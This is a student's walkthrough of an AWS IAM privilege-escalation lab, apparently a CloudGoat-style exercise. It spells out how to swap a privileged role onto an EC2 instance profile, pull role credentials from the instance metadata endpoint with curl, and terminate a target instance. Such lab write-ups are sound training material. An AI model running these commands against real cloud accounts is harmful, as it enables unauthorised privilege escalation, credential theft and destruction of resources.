# Know who am I 

I used the command "aws sts get-caller-identity --profile Kerrigan" to confirm who I am. Kerrigan is the correct user to work on my lab. 

{
    "UserId": "AIDAX57PRAJVF4CONJ6JM",
    "Account": "545426309738",
    "Arn": "arn:aws:iam::545426309738:user/cg-kerrigan-iam_privesc_by_attachment-abc123xyz"
}

# Identify my target

I need to know what is my target so I list all instances on my profile. I found it so this is the target's information.

cg-super-critical-security-server-iam_privesc_by_attachment-abc123xyz
i-09824c0f648aab501


# Delette instance test 

I type "aws ec2 terminate-instances --instance-ids i-09824c0f648aab501 --profile kerrigan --region us-east-1" command to delette the machine however it shows an error message: "An error occurred: (UnauthorizedOperation)". The final result is not succesfull.

# Check IAM reasources

I need to figure out why I get the last step message so I decide to list the machine's instance profiles and roles filtering by Kerrigan profile. Why? An EC2 instance use the role through an instance profile.


InstanceProfileName: cg-ec2-meek-instance-profile-iam_privesc_by_attachment-abc123xyz 
Role: cg-ec2-meek-role-iam_privesc_by_attachment-abc123xyz


# Check kerringan's IAM list roles

Then, I check all IAM list roles which are associate to kerringan profile. Meek-role- is associate to the instance profile which we saw previously. So, mighty-role should have more privilegies.

cg-ec2-meek-role-iam_privesc_by_attachment-abc123xyz
cg-ec2-mighty-role-iam_privesc_by_attachment-abc123xyz


# Swap Roles on the Instance Profile

The next step is I have to get mighty-role-iam from meek-role-iam. How? I remove the meek role from the instance profile so the instance profile doesn't have a role attached now. After, I attach the mighty role to the same instance profile. In this moment I get high permissions. 

Remove the meek role:
aws iam remove-role-from-instance-profile --instance-profile-name cg-ec2-meek-instance-profile-iam_privesc_by_attachment-abc123xyz --role-name cg-ec2-meek-role-iam_privesc_by_attachment-abc123xyz --profile Kerrigan

Add the mighty role:
aws iam add-role-to-instance-profile --instance-profile-name cg-ec2-meek-instance-profile-iam_privesc_by_attachment-abc123xyz --role-name cg-ec2-mighty-role-iam_privesc_by_attachment-abc123xyz --profile Kerrigan

# Collect EC2 Launch Information

My next step is launch a new EC2 instance to delete my target from there. Before to create a new EC2 instance, I need to know AMI ID, Subnet ID, and Security Group ID. 

ami-04680790a315cd58d
subnet-0c953eb3802d81d04
sg-0ba5a9c75b4a5f34e

# Connection to the new ECS instance (I haven't launch yet)

I have to find a way to connect to my new machine when I deploy it. The easy way is create a private key file. Also, I have to give a readable permission for me so I use the command "chmod 400 pwned.pem"

# Create my new EC2 instance

I launch a new EC2 instance using all information which I already get. I use this command. 

aws ec2 run-instances   --image-id ami-04680790a315cd58d   --instance-type t2.micro   --iam-instance-profile Name="cg-ec2-meek-instance-profile-iam_privesc_by_attachment-abc123xyz"   --key-name pwned   --network-interfaces "AssociatePublicIpAddress=true,DeviceIndex=0,SubnetId=subnet-0c953eb3802d81d04,Groups=sg-0ba5a9c75b4a5f34e" --profile kerrigan   --region us-east-1

Then, I chech if the machine is working

Ec2 instance: i-080acf76c13348cc6
Ip public:34.201.32.128
State: running

# Connection to my new EC2 instance

I use this command collecting my previous key and my ip public. 

ssh -i pwned.pem ubuntu@34.201.32.128

# Check my privileges on my new EC2 instance

I need to be sure about my permissions on my new ec2 instance to know if I can delete my EC2 target. I run this command "curl http://169.254.169.254/latest/meta-data/iam/security-credentials/" and I get the IAM role cg-ec2-mighty-role-iam_privesc_by_attachment-abc123xyz.

After, I get the credentials whit the command "curl http://169.254.169.254/latest/meta-data/iam/security-credentials/cg-ec2-mighty-role-iam_privesc_by_attachment-abc123xyz" 


"Code" : "Success",

# Terminate the EC2 Target 

I run a command using some information which I already collect. command " aws ec2 terminate-instances --instance-ids i-09824c0f648aab501 --region us-east-1". 

Result: 

"TerminatingInstances": [
        {
            "CurrentState": {
                "Code": 32,
                "Name": "shutting-down"
            },
            "InstanceId": "i-09824c0f648aab501",
            "PreviousState": {
                "Code": 16,
                "Name": "running"
            }
        }
    ]

## Check if the target was terminate

I run this command "aws ec2 describe-instances --query 'Reservations[*].Instances[*].[InstanceId,Tags[?Key==`Name`].Value|[0],State.Name]' --output table --profile kerrigan --region us-east-1" where I could see mi EC2 instance terminated state.


## reflections ##

This lab helped me understand how IAM permission mistakes can create security risks. I could not terminate the EC2 instance directly, but I was able to change the instance profile role. When I replaced the meek role with the mighty role, the EC2 instance received higher permissions. IAM roles and instance profiles must be protected. If an user can change roles, they can get more permissions than the should have. This is a big security breach which can give access to important resources.

